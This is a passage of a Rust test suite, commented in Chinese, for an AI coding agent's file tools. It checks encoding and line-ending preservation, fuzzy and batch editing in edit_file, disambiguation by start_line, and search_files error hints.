            &serde_json::json!({"file_path": "output.txt", "content": "hello"}),
        )
        .await
        .unwrap();

    assert!(result.success);

    // 验证文件内容
    let content = tokio::fs::read_to_string(temp_dir.path().join("output.txt"))
        .await
        .unwrap();
    assert_eq!(content, "hello");
}

#[tokio::test]
async fn test_write_file_creates_parent_dirs() {
    let temp_dir = tempfile::tempdir().unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    let result = executor
        .execute(
            "write_file",
            &serde_json::json!({"file_path": "sub/dir/output.txt", "content": "nested"}),
        )
        .await
        .unwrap();

    assert!(result.success);

    let content = tokio::fs::read_to_string(temp_dir.path().join("sub/dir/output.txt"))
        .await
        .unwrap();
    assert_eq!(content, "nested");
}

/// 覆盖既有文件时必须保留 UTF-8 BOM。
///
/// 2026-11-21 实测缺陷：`write_file` 直接写 `content.as_bytes()`，带 BOM 的
/// 文件（PowerShell `Set-Content -Encoding utf8BOM`、部分 Windows 工具链产物）
/// 被覆盖后 BOM 静默消失，依赖 BOM 判定编码的工具随之误判。
#[tokio::test]
async fn test_write_file_preserves_utf8_bom() {
    let temp_dir = tempfile::tempdir().unwrap();
    let file_path = temp_dir.path().join("bom.txt");
    tokio::fs::write(&file_path, [0xEF, 0xBB, 0xBF, b'a', b'\n'])
        .await
        .unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));
    let result = executor
        .execute(
            "write_file",
            &serde_json::json!({"file_path": "bom.txt", "content": "a\nB\n"}),
        )
        .await
        .unwrap();
    assert!(result.success, "覆盖写入应成功: {:?}", result.error);

    let bytes = tokio::fs::read(&file_path).await.unwrap();
    assert!(
        bytes.starts_with(&[0xEF, 0xBB, 0xBF]),
        "原有 UTF-8 BOM 必须保留: {:?}",
        bytes
    );
    assert_eq!(&bytes[3..], b"a\nB\n");
}

/// 新建文件不得凭空添加 BOM（保真只针对既有文件）。
#[tokio::test]
async fn test_write_file_new_file_has_no_bom() {
    let temp_dir = tempfile::tempdir().unwrap();
    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));
    executor
        .execute(
            "write_file",
            &serde_json::json!({"file_path": "fresh.txt", "content": "hello"}),
        )
        .await
        .unwrap();

    let bytes = tokio::fs::read(temp_dir.path().join("fresh.txt"))
        .await
        .unwrap();
    assert_eq!(bytes, b"hello", "新文件必须是 UTF-8 无 BOM");
}

/// 覆盖 GBK 文件时必须按 GBK 写回，而不是静默转成 UTF-8。
///
/// 2026-11-21 实测缺陷：原 GBK 文件被 `write_file` 覆盖后变成 UTF-8 字节，
/// 原编辑器/编译器再按 GBK 打开即乱码（「你好世界」→「浣犲ソ涓栫晫」）。
/// `edit_file` 早已通过 H2 编码对称修复保真，`write_file` 此前漏了这条路径。
#[cfg(windows)]
#[tokio::test]
async fn test_write_file_preserves_gbk_encoding() {
    let temp_dir = tempfile::tempdir().unwrap();
    let file_path = temp_dir.path().join("gbk.txt");
    // 「你好」的 GBK 字节 + CRLF
    tokio::fs::write(&file_path, [0xC4, 0xE3, 0xBA, 0xC3, b'\r', b'\n'])
        .await
        .unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));
    let result = executor
        .execute(
            "write_file",
            &serde_json::json!({"file_path": "gbk.txt", "content": "你好世界\n"}),
        )
        .await
        .unwrap();
    assert!(result.success, "GBK 文件覆盖应成功: {:?}", result.error);

    let bytes = tokio::fs::read(&file_path).await.unwrap();
    let (decoded, _, had_errors) = encoding_rs::GBK.decode(&bytes);
    assert!(!had_errors, "写回字节必须仍是合法 GBK: {:?}", bytes);
    assert_eq!(decoded, "你好世界\n", "GBK 往返不得改变文本");
    assert!(
        !bytes.starts_with(&[0xE4, 0xBD, 0xA0]),
        "不得被静默转成 UTF-8（「你」的 UTF-8 前缀）"
    );
}

// ── edit_file 测试 ──

#[tokio::test]
async fn test_edit_file_basic() {
    let temp_dir = tempfile::tempdir().unwrap();
    let file_path = temp_dir.path().join("edit.txt");
    tokio::fs::write(&file_path, "hello world").await.unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    let result = executor
        .execute(
            "edit_file",
            &serde_json::json!({"file_path": "edit.txt", "old_str": "world", "new_str": "rust"}),
        )
        .await
        .unwrap();

    assert!(result.success);

    let content = tokio::fs::read_to_string(&file_path).await.unwrap();
    assert_eq!(content, "hello rust");
}

#[tokio::test]
async fn test_edit_file_no_match() {
    let temp_dir = tempfile::tempdir().unwrap();
    let file_path = temp_dir.path().join("edit.txt");
    tokio::fs::write(&file_path, "hello world").await.unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    let result = executor
            .execute("edit_file", &serde_json::json!({"file_path": "edit.txt", "old_str": "not_found", "new_str": "rust"}))
            .await;

    assert!(result.is_err());
}

#[tokio::test]
async fn test_edit_file_multiple_matches() {
    let temp_dir = tempfile::tempdir().unwrap();
    let file_path = temp_dir.path().join("edit.txt");
    tokio::fs::write(&file_path, "aaa bbb aaa").await.unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    let result = executor
        .execute(
            "edit_file",
            &serde_json::json!({"file_path": "edit.txt", "old_str": "aaa", "new_str": "ccc"}),
        )
        .await;

    assert!(result.is_err());
}

// ── edit_file 容错：大小写敏感（防误替换）+ 整行空白容忍 ──

#[tokio::test]
async fn test_edit_file_case_mismatch_not_matched() {
    // 大小写不同不得静默替换（旧 fuzzy 小写化可能误改标识符）
    let temp_dir = tempfile::tempdir().unwrap();
    let file_path = temp_dir.path().join("admin.php");
    tokio::fs::write(
        &file_path,
        "Session::set('adminPower', $admin['adminpower']);",
    )
    .await
    .unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    let result = executor
        .execute(
            "edit_file",
            &serde_json::json!({
                "file_path": "admin.php",
                "old_str": "Session::set('adminPower', $admin['adminPower']);",
                "new_str": "Session::set('adminPower', $admin['adminpower']);"
            }),
        )
        .await;

    assert!(result.is_err(), "大小写不一致必须报错而不是替换");
    let content = tokio::fs::read_to_string(&file_path).await.unwrap();
    assert_eq!(content, "Session::set('adminPower', $admin['adminpower']);");
}

#[tokio::test]
async fn test_edit_file_whole_line_whitespace_tolerant() {
    // old_str 缩进与文件不同（非逐字子串）：整行空白容忍命中，保留文件原缩进
    let temp_dir = tempfile::tempdir().unwrap();
    let file_path = temp_dir.path().join("w.rs");
    tokio::fs::write(&file_path, "fn f() {\n    do_work();\n    done();\n}\n")
        .await
        .unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    let result = executor
        .execute(
            "edit_file",
            &serde_json::json!({
                "file_path": "w.rs",
                "old_str": "  do_work();\n  done();",
                "new_str": "do_work();\ndone2();"
            }),
        )
        .await
        .unwrap();

    assert!(result.success);
    let content = tokio::fs::read_to_string(&file_path).await.unwrap();
    assert_eq!(content, "fn f() {\n    do_work();\n    done2();\n}\n");
}

#[tokio::test]
async fn test_edit_file_fuzzy_crlf() {
    let temp_dir = tempfile::tempdir().unwrap();
    let file_path = temp_dir.path().join("win.txt");
    // old_str（LF）与文件（CRLF）换行不同：行尾容忍匹配，写回保留 CRLF
    tokio::fs::write(&file_path, "line one\r\nline two")
        .await
        .unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    let result = executor
        .execute(
            "edit_file",
            &serde_json::json!({
                "file_path": "win.txt",
                "old_str": "line one\nline two",
                "new_str": "line one\nline TWO"
            }),
        )
        .await
        .unwrap();

    assert!(result.success);
    let content = tokio::fs::read_to_string(&file_path).await.unwrap();
    assert_eq!(content, "line one\r\nline TWO");
}

/// 混合换行文件：编辑少数派 EOL 段落时，匹配与写回都按**该段落自身**的换行。
///
/// 2026-11-21 压测发现：旧实现按全文件多数派决定 EOL，LF 段落会被写成 CRLF，
/// 「只改一行」的编辑因此污染同段其余行、凭空制造整段 diff。
#[tokio::test]
async fn test_edit_file_preserves_mixed_eol_segment() {
    let temp_dir = tempfile::tempdir().unwrap();
    let file_path = temp_dir.path().join("mixed.txt");
    // CRLF 与 LF 各 2 处：多数派判定会落到 CRLF，而目标段落是 LF。
    let original = "alpha\r\nx1\nx2\nomega\r\n";
    tokio::fs::write(&file_path, original).await.unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    // old_str 用 LF：多数派口径的 CRLF 针头打不中，需回退到少数派口径
    let result = executor
        .execute(
            "edit_file",
            &serde_json::json!({
                "file_path": "mixed.txt",
                "old_str": "x1\nx2",
                "new_str": "y1\ny2"
            }),
        )
        .await
        .unwrap();
    assert!(result.success, "混合换行段落应能被匹配: {:?}", result.error);

    let content = tokio::fs::read_to_string(&file_path).await.unwrap();
    assert_eq!(
        content, "alpha\r\ny1\ny2\nomega\r\n",
        "LF 段落必须保持 LF，CRLF 段落必须保持 CRLF"
    );
}

/// 混合换行的反方向：LF 占多数、目标段落是 CRLF 时，写回必须是 CRLF。
///
/// 这条锁的是 `span_prefers_crlf` 的「区间含 CRLF → CRLF」分支。若退回全文件
/// 多数派（LF），CRLF 段落会被写成裸 LF，同段其余行同样被污染。
#[tokio::test]
async fn test_edit_file_preserves_mixed_eol_crlf_segment_under_lf_majority() {
    let temp_dir = tempfile::tempdir().unwrap();
    let file_path = temp_dir.path().join("mixed2.txt");
    // LF 3 处 / CRLF 2 处 → 全文件多数派是 LF，而目标段落是 CRLF。
    let original = "a\nb\nx1\r\nx2\r\nc\n";
    tokio::fs::write(&file_path, original).await.unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    let result = executor
        .execute(
            "edit_file",
            &serde_json::json!({
                "file_path": "mixed2.txt",
                "old_str": "x1\r\nx2",
                "new_str": "y1\r\ny2"
            }),
        )
        .await
        .unwrap();
    assert!(result.success, "CRLF 段落应能被匹配: {:?}", result.error);

    let content = tokio::fs::read_to_string(&file_path).await.unwrap();
    assert_eq!(
        content, "a\nb\ny1\r\ny2\r\nc\n",
        "CRLF 段落必须保持 CRLF，LF 段落必须保持 LF"
    );
}

/// 批量编辑：同一次 `edits[]` 里既要改 LF 段落、又要改 CRLF 段落时，
/// 每条编辑必须**各按自己区间**的 EOL 写回，不能共用一个全文件口径。
///
/// 单编辑路径的回归已由上一条测试覆盖；此处锁的是 `execute_edit_file`
/// 批量分支里逐条调用 `span_prefers_crlf` 的行为——若哪次重构把 EOL 判定
/// 提到循环外按文件多数派算一次，这条会立刻失败。
#[tokio::test]
async fn test_edit_file_batch_preserves_each_span_eol() {
    let temp_dir = tempfile::tempdir().unwrap();
    let file_path = temp_dir.path().join("mixed_batch.txt");
    // CRLF 4 处 / LF 2 处 → 全文件多数派是 CRLF，而第一条编辑落在 LF 段落。
    let original = "a\r\nb\r\nx1\nx2\nc\r\nd\r\n";
    tokio::fs::write(&file_path, original).await.unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    let result = executor
        .execute(
            "edit_file",
            &serde_json::json!({
                "file_path": "mixed_batch.txt",
                "edits": [
                    {"old_str": "x1\nx2", "new_str": "p1\np2"},
                    {"old_str": "c\r\nd", "new_str": "q1\r\nq2"}
                ]
            }),
        )
        .await
        .unwrap();
    assert!(result.success, "两条编辑都应匹配: {:?}", result.error);

    let content = tokio::fs::read_to_string(&file_path).await.unwrap();
    assert_eq!(
        content, "a\r\nb\r\np1\np2\nq1\r\nq2\r\n",
        "LF 段落保持 LF、CRLF 段落保持 CRLF，不得统一成文件多数派"
    );
}

/// 单行改多行：新插入的换行必须沿用**目标行所在段落**的 EOL，而不是文件多数派。
///
/// 2026-11-21 实测缺陷：CRLF 占多数的混合文件里改唯一的 LF 行，旧实现按多数派
/// 插出 CRLF，在 LF 段落内部制造混排（反向同理）。修复后先看所在行行尾。
#[tokio::test]
async fn test_edit_file_single_line_span_uses_own_line_eol() {
    let temp_dir = tempfile::tempdir().unwrap();
    let registry = Arc::new(ToolRegistry::default());

    // CRLF 3 处 / LF 1 处 → 多数派 CRLF，但目标行是 LF：必须插 LF。
    let lf_case = temp_dir.path().join("lf_target.txt");
    tokio::fs::write(&lf_case, "a\r\nb\r\nx\nc\r\n")
        .await
        .unwrap();
    let executor = ToolExecutor::new(registry.clone(), test_context(temp_dir.path()));
    let result = executor
        .execute(
            "edit_file",
            &serde_json::json!({
                "file_path": "lf_target.txt",
                "old_str": "x",
                "new_str": "x1\nx2"
            }),
        )
        .await
        .unwrap();
    assert!(result.success, "单行编辑应能匹配: {:?}", result.error);
    assert_eq!(
        tokio::fs::read_to_string(&lf_case).await.unwrap(),
        "a\r\nb\r\nx1\nx2\nc\r\n",
        "LF 行内插入的换行必须是 LF，不得被文件多数派 CRLF 污染"
    );

    // 反方向：LF 占多数、目标行是 CRLF → 必须插 CRLF。
    let crlf_case = temp_dir.path().join("crlf_target.txt");
    tokio::fs::write(&crlf_case, "a\nb\nx\r\nc\n")
        .await
        .unwrap();
    let result = executor
        .execute(
            "edit_file",
            &serde_json::json!({
                "file_path": "crlf_target.txt",
                "old_str": "x",
                "new_str": "x1\nx2"
            }),
        )
        .await
        .unwrap();
    assert!(result.success, "单行编辑应能匹配: {:?}", result.error);
    assert_eq!(
        tokio::fs::read_to_string(&crlf_case).await.unwrap(),
        "a\nb\nx1\r\nx2\r\nc\n",
        "CRLF 行内插入的换行必须是 CRLF"
    );
}

/// 末行没有结尾换行时，退回**上一行**的行尾风格（而不是文件多数派）。
#[tokio::test]
async fn test_edit_file_last_line_without_eol_uses_previous_line_eol() {
    let temp_dir = tempfile::tempdir().unwrap();
    let file_path = temp_dir.path().join("no_tail.txt");
    // 上一行是 LF，文件多数派却是 CRLF。
    tokio::fs::write(&file_path, "a\r\nb\r\nc\nx")
        .await
        .unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));
    let result = executor
        .execute(
            "edit_file",
            &serde_json::json!({
                "file_path": "no_tail.txt",
                "old_str": "x",
                "new_str": "x1\nx2"
            }),
        )
        .await
        .unwrap();
    assert!(result.success, "末行编辑应能匹配: {:?}", result.error);
    assert_eq!(
        tokio::fs::read_to_string(&file_path).await.unwrap(),
        "a\r\nb\r\nc\nx1\nx2",
        "末行无换行时应沿用上一行的 LF"
    );
}

/// 整个文件只有一行且无换行：没有任何行尾可依，才回落文件多数派口径。
#[tokio::test]
async fn test_edit_file_single_line_file_falls_back_to_majority() {
    let temp_dir = tempfile::tempdir().unwrap();
    let file_path = temp_dir.path().join("one_line.txt");
    tokio::fs::write(&file_path, "x").await.unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));
    let result = executor
        .execute(
            "edit_file",
            &serde_json::json!({
                "file_path": "one_line.txt",
                "old_str": "x",
                "new_str": "x1\nx2"
            }),
        )
        .await
        .unwrap();
    assert!(result.success, "单行文件编辑应能匹配: {:?}", result.error);
    assert_eq!(
        tokio::fs::read_to_string(&file_path).await.unwrap(),
        "x1\nx2",
        "无任何行尾线索时保持 new_str 原样（多数派为 LF）"
    );
}

#[tokio::test]
async fn test_edit_file_fuzzy_multiple_start_line_disambiguation() {
    // 同一片段整行空白容忍命中 2 处（缩进 4 / 6 空格不同），old_str 为 2 空格缩进：
    // 精确 0 命中、整行匹配 2 处，须靠 start_line ±5 行窗口消歧。
    let temp_dir = tempfile::tempdir().unwrap();
    let file_path = temp_dir.path().join("dup.rs");
    let original = "\
fn alpha() {
    let x = compute();
    println!(\"{}\", x);
}
// pad
// pad
// pad
// pad
// pad
// pad
// pad
// pad
fn beta() {
      let x = compute();
    println!(\"{}\", x);
}
";
    tokio::fs::write(&file_path, original).await.unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    // old_str 两行均为 2 空格缩进：精确 0 命中；normalize 后与 alpha(第2行)/
    // beta(第14行) 两处内容相同。
    let old = "  let x = compute();\n  println!(\"{}\", x);";

    // 1) 不传 start_line：失败，错误必须列出两处匹配的具体行号
    let err = executor
        .execute(
            "edit_file",
            &serde_json::json!({
                "file_path": "dup.rs",
                "old_str": old,
                "new_str": "let x = compute();\n    println!(\"replaced\");"
            }),
        )
        .await
        .unwrap_err()
        .to_string();
    assert!(err.contains("匹配 2 处"), "{}", err);
    assert!(err.contains("2, 14"), "{}", err);

    // 2) start_line=2：±5 行窗口只覆盖 alpha 块，仅替换 alpha，beta 原样保留
    let result = executor
        .execute(
            "edit_file",
            &serde_json::json!({
                "file_path": "dup.rs",
                "old_str": old,
                "new_str": "let x = compute();\n    println!(\"replaced\");",
                "start_line": 2
            }),
        )
        .await
        .unwrap();
    assert!(result.success, "alpha 窗口消歧应成功: {:?}", result.error);
    let content = tokio::fs::read_to_string(&file_path).await.unwrap();
    assert!(
        content.contains("    let x = compute();\n    println!(\"replaced\");"),
        "alpha 块应被替换:\n{}",
        content
    );
    assert!(
        content.contains("      let x = compute();\n    println!(\"{}\", x);"),
        "beta 块应保持原样:\n{}",
        content
    );

    // 3) 恢复原文件，start_line=14：窗口只覆盖 beta 块，仅替换 beta
    tokio::fs::write(&file_path, original).await.unwrap();
    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));
    let result = executor
        .execute(
            "edit_file",
            &serde_json::json!({
                "file_path": "dup.rs",
                "old_str": old,
                "new_str": "let x = compute();\n    println!(\"beta replaced\");",
                "start_line": 14
            }),
        )
        .await
        .unwrap();
    assert!(result.success, "beta 窗口消歧应成功: {:?}", result.error);
    let content = tokio::fs::read_to_string(&file_path).await.unwrap();
    assert!(
        content.contains("      let x = compute();\n    println!(\"beta replaced\");"),
        "beta 块应被替换:\n{}",
        content
    );
    assert!(
        content.contains("    let x = compute();\n    println!(\"{}\", x);"),
        "alpha 块应保持原样:\n{}",
        content
    );

    // 4) start_line 落在两块之间（窗口内 0 处）：明确报"附近找到 0 处"。
    // 先恢复原文件：第 3 步已替换 beta，否则只剩一处匹配会直接自动替换。
    tokio::fs::write(&file_path, original).await.unwrap();
    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));
    let result = executor
        .execute(
            "edit_file",
            &serde_json::json!({
                "file_path": "dup.rs",
                "old_str": old,
                "new_str": "let x = compute();\n    println!(\"miss\");",
                "start_line": 8
            }),
        )
        .await;
    let err = result.unwrap_err().to_string();
    assert!(err.contains("附近（±5 行）找到 0 处"), "{}", err);
}

/// 相邻重复片段（相隔 < ±5 行窗口）也必须能用 start_line 精确消歧。
///
/// 2026-11-21 压测 D4 实证：旧实现要求「窗口内恰好一处」，两处相隔 3 行时
/// 窗口恒含两处 → 永远失败，而错误信息仍建议「传 start_line 消歧」，模型
/// 会在同一报错上反复重试直到被 Doom Loop 拦截。
#[tokio::test]
async fn test_edit_file_start_line_disambiguates_adjacent_duplicates() {
    let temp_dir = tempfile::tempdir().unwrap();
    let file_path = temp_dir.path().join("adjacent.rs");
    let original = "\
fn a() {
    println!(\"x\");
}
fn b() {
    println!(\"x\");
}
";
    tokio::fs::write(&file_path, original).await.unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    // 1) 不传 start_line：两处命中 → 必须失败并列出两处行号
    let err = executor
        .execute(
            "edit_file",
            &serde_json::json!({
                "file_path": "adjacent.rs",
                "old_str": "println!(\"x\");",
                "new_str": "println!(\"y\");"
            }),
        )
        .await
        .unwrap_err()
        .to_string();
    assert!(err.contains("匹配 2 处"), "{}", err);
    assert!(err.contains("2, 5"), "{}", err);

    // 2) start_line=5 精确指向第二处：距离唯一最近 → 成功且只改第二处
    let result = executor
        .execute(
            "edit_file",
            &serde_json::json!({
                "file_path": "adjacent.rs",
                "old_str": "println!(\"x\");",
                "new_str": "println!(\"y\");",
                "start_line": 5
            }),
        )
        .await
        .unwrap();
    assert!(
        result.success,
        "相邻重复片段应能用 start_line 消歧: {:?}",
        result.error
    );
    let content = tokio::fs::read_to_string(&file_path).await.unwrap();
    assert_eq!(
        content,
        "fn a() {\n    println!(\"x\");\n}\nfn b() {\n    println!(\"y\");\n}\n"
    );

    // 3) 距离并列（两处与 start_line 等距）→ 仍报错，不猜位置。
    // 两处匹配位于第 2 行与第 6 行，start_line=4 时距离同为 2。
    let tie_path = temp_dir.path().join("tie.rs");
    let tie_original = "\
fn a() {
    println!(\"x\");
}
// pad
fn b() {
    println!(\"x\");
}
";
    tokio::fs::write(&tie_path, tie_original).await.unwrap();
    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));
    let err = executor
        .execute(
            "edit_file",
            &serde_json::json!({
                "file_path": "tie.rs",
                "old_str": "println!(\"x\");",
                "new_str": "println!(\"z\");",
                "start_line": 4
            }),
        )
        .await
        .unwrap_err()
        .to_string();
    assert!(err.contains("距离相同"), "{}", err);
    // 等距时不得写盘
    assert_eq!(
        tokio::fs::read_to_string(&tie_path).await.unwrap(),
        tie_original
    );
}

// ── edit_file 批量编辑（edits[]）与 NFKC 模糊层 ──

#[tokio::test]
async fn test_edit_file_batch_edits_applies_all_and_reports_patch() {
    let temp_dir = tempfile::tempdir().unwrap();
    let file_path = temp_dir.path().join("batch.txt");
    tokio::fs::write(&file_path, "alpha\nbeta\ngamma\n")
        .await
        .unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    let result = executor
        .execute(
            "edit_file",
            &serde_json::json!({
                "file_path": "batch.txt",
                "edits": [
                    {"old_str": "alpha", "new_str": "ALPHA"},
                    {"old_str": "gamma", "new_str": "GAMMA"}
                ]
            }),
        )
        .await
        .unwrap();

    assert!(result.success, "{:?}", result.error);
    let content = tokio::fs::read_to_string(&file_path).await.unwrap();
    assert_eq!(content, "ALPHA\nbeta\nGAMMA\n");

    let summary = result.content.unwrap_or_default();
    assert!(summary.contains("替换: 2 处"), "{}", summary);
    assert!(summary.contains("2 条编辑"), "{}", summary);
    assert!(summary.contains("编辑行: 1, 3"), "{}", summary);

    // 结构化 patch 走 metadata（不进模型可见内容）
    let patch = result.metadata.get("patch").expect("应产出 unified patch");
    assert!(patch.contains("--- a/"), "{}", patch);
    assert!(patch.contains("@@"), "{}", patch);
    assert_eq!(
        result.metadata.get("changed_lines").map(String::as_str),
        Some("1,3")
    );
    assert_eq!(
        result
            .metadata
            .get("first_changed_line")
            .map(String::as_str),
        Some("1")
    );
}

#[tokio::test]
async fn test_edit_file_batch_rejects_overlapping_edits_without_writing() {
    let temp_dir = tempfile::tempdir().unwrap();
    let file_path = temp_dir.path().join("overlap.txt");
    tokio::fs::write(&file_path, "hello world\n").await.unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    let err = executor
        .execute(
            "edit_file",
            &serde_json::json!({
                "file_path": "overlap.txt",
                "edits": [
                    {"old_str": "hello world", "new_str": "hi world"},
                    {"old_str": "world", "new_str": "there"}
                ]
            }),
        )
        .await
        .unwrap_err()
        .to_string();

    assert!(err.contains("重叠"), "{}", err);
    assert!(
        err.contains("edits[0]") && err.contains("edits[1]"),
        "{}",
        err
    );
    let content = tokio::fs::read_to_string(&file_path).await.unwrap();
    assert_eq!(content, "hello world\n", "校验失败不得写盘");
}

#[tokio::test]
async fn test_edit_file_batch_missing_edit_writes_nothing() {
    let temp_dir = tempfile::tempdir().unwrap();
    let file_path = temp_dir.path().join("atomic.txt");
    tokio::fs::write(&file_path, "one\ntwo\n").await.unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    let err = executor
        .execute(
            "edit_file",
            &serde_json::json!({
                "file_path": "atomic.txt",
                "edits": [
                    {"old_str": "one", "new_str": "ONE"},
                    {"old_str": "not_found", "new_str": "X"}
                ]
            }),
        )
        .await
        .unwrap_err()
        .to_string();

    assert!(err.contains("edits[1]"), "应点名失败的是第 2 条: {}", err);
    assert!(err.contains("0 处匹配"), "{}", err);
    let content = tokio::fs::read_to_string(&file_path).await.unwrap();
    assert_eq!(content, "one\ntwo\n", "任一条失败都不得产生部分写入");
}

#[tokio::test]
async fn test_edit_file_batch_replace_all_inside_item() {
    let temp_dir = tempfile::tempdir().unwrap();
    let file_path = temp_dir.path().join("all.txt");
    tokio::fs::write(&file_path, "x + x\n").await.unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    let result = executor
        .execute(
            "edit_file",
            &serde_json::json!({
                "file_path": "all.txt",
                "edits": [{"old_str": "x", "new_str": "y", "replace_all": true}]
            }),
        )
        .await
        .unwrap();

    assert!(result.success, "{:?}", result.error);
    let content = tokio::fs::read_to_string(&file_path).await.unwrap();
    assert_eq!(content, "y + y\n");
}

#[tokio::test]
async fn test_edit_file_rejects_mixed_edits_and_old_str() {
    let temp_dir = tempfile::tempdir().unwrap();
    tokio::fs::write(temp_dir.path().join("mix.txt"), "abc")
        .await
        .unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    let err = executor
        .execute(
            "edit_file",
            &serde_json::json!({
                "file_path": "mix.txt",
                "edits": [{"old_str": "a", "new_str": "A"}],
                "old_str": "b",
                "new_str": "B"
            }),
        )
        .await
        .unwrap_err()
        .to_string();

    assert!(err.contains("不要同时传"), "{}", err);
}

#[tokio::test]
async fn test_edit_file_nfkc_fuzzy_matches_fullwidth_and_smart_quotes() {
    let temp_dir = tempfile::tempdir().unwrap();
    let file_path = temp_dir.path().join("cn.txt");
    // 文件用智能引号 + 全角括号；模型给出的 old_str 是 ASCII 形态
    let original = "let s = \u{201C}hello\u{201D}\u{FF08}全角\u{FF09};\nlet t = 1;\n";
    tokio::fs::write(&file_path, original).await.unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    let result = executor
        .execute(
            "edit_file",
            &serde_json::json!({
                "file_path": "cn.txt",
                "old_str": "let s = \"hello\"(全角);",
                "new_str": "let s = \"hi\"(ascii);"
            }),
        )
        .await
        .unwrap();

    assert!(result.success, "{:?}", result.error);
    let content = tokio::fs::read_to_string(&file_path).await.unwrap();
    assert_eq!(content, "let s = \"hi\"(ascii);\nlet t = 1;\n");
    let summary = result.content.unwrap_or_default();
    assert!(summary.contains("NFKC"), "应提示走了模糊匹配: {}", summary);
}

#[tokio::test]
async fn test_edit_file_nfkc_fuzzy_preserves_crlf_and_untouched_bytes() {
    let temp_dir = tempfile::tempdir().unwrap();
    let file_path = temp_dir.path().join("win_cn.txt");
    // CRLF + 全角冒号；old_str 用 LF + ASCII 冒号
    let original = "name\u{FF1A}demo\r\nkeep\u{3000}  spaced\r\ntail\r\n";
    tokio::fs::write(&file_path, original).await.unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    let result = executor
        .execute(
            "edit_file",
            &serde_json::json!({
                "file_path": "win_cn.txt",
                "old_str": "name:demo",
                "new_str": "name:prod"
            }),
        )
        .await
        .unwrap();

    assert!(result.success, "{:?}", result.error);
    let content = tokio::fs::read_to_string(&file_path).await.unwrap();
    // 替换只落在命中行，其余行（含行内空格）保持原字节；换行仍为 CRLF
    assert_eq!(content, "name:prod\r\nkeep\u{3000}  spaced\r\ntail\r\n");
}

// ── delete_file 测试 ──

// ── search_files 测试 ──

#[tokio::test]
async fn test_search_files() {
    let temp_dir = tempfile::tempdir().unwrap();
    tokio::fs::write(temp_dir.path().join("a.rs"), "")
        .await
        .unwrap();
    tokio::fs::write(temp_dir.path().join("b.txt"), "")
        .await
        .unwrap();
    tokio::fs::write(temp_dir.path().join("c.rs"), "")
        .await
        .unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    let result = executor
        .execute("search_files", &serde_json::json!({"pattern": "**/*.rs"}))
        .await
        .unwrap();

    assert!(result.success);
    let content = result.content.unwrap();
    assert!(content.contains("a.rs"));
    assert!(content.contains("c.rs"));
    assert!(!content.contains("b.txt"));
}

/// 2026-12-21：pattern 的前缀目录不存在时（如 `crates/sinocode-tui/src/**/*.rs`
/// 而仓库里没有该 crate），除 `no files match` 外必须指出真实存在的目录。
///
/// 会话实证：模型按推测拼出路径，只拿到一句 no files match，随后原样重试一次；
/// 前缀目录不存在属于「路径拼错」，与「真的没有匹配」是两回事。
#[tokio::test]
async fn test_search_files_missing_prefix_dir_lists_real_dirs() {
    let temp_dir = tempfile::tempdir().unwrap();
    tokio::fs::create_dir_all(temp_dir.path().join("crates/sinocode-cli/src"))
        .await
        .unwrap();
    tokio::fs::write(temp_dir.path().join("crates/sinocode-cli/src/tui.rs"), "")
        .await
        .unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    let result = executor
        .execute(
            "search_files",
            &serde_json::json!({"pattern": "crates/sinocode-tui/src/**/*.rs"}),
        )
        .await
        .unwrap();

    assert!(result.success);
    let content = result.content.unwrap();
    assert!(content.contains("no files match"), "{content}");
    assert!(
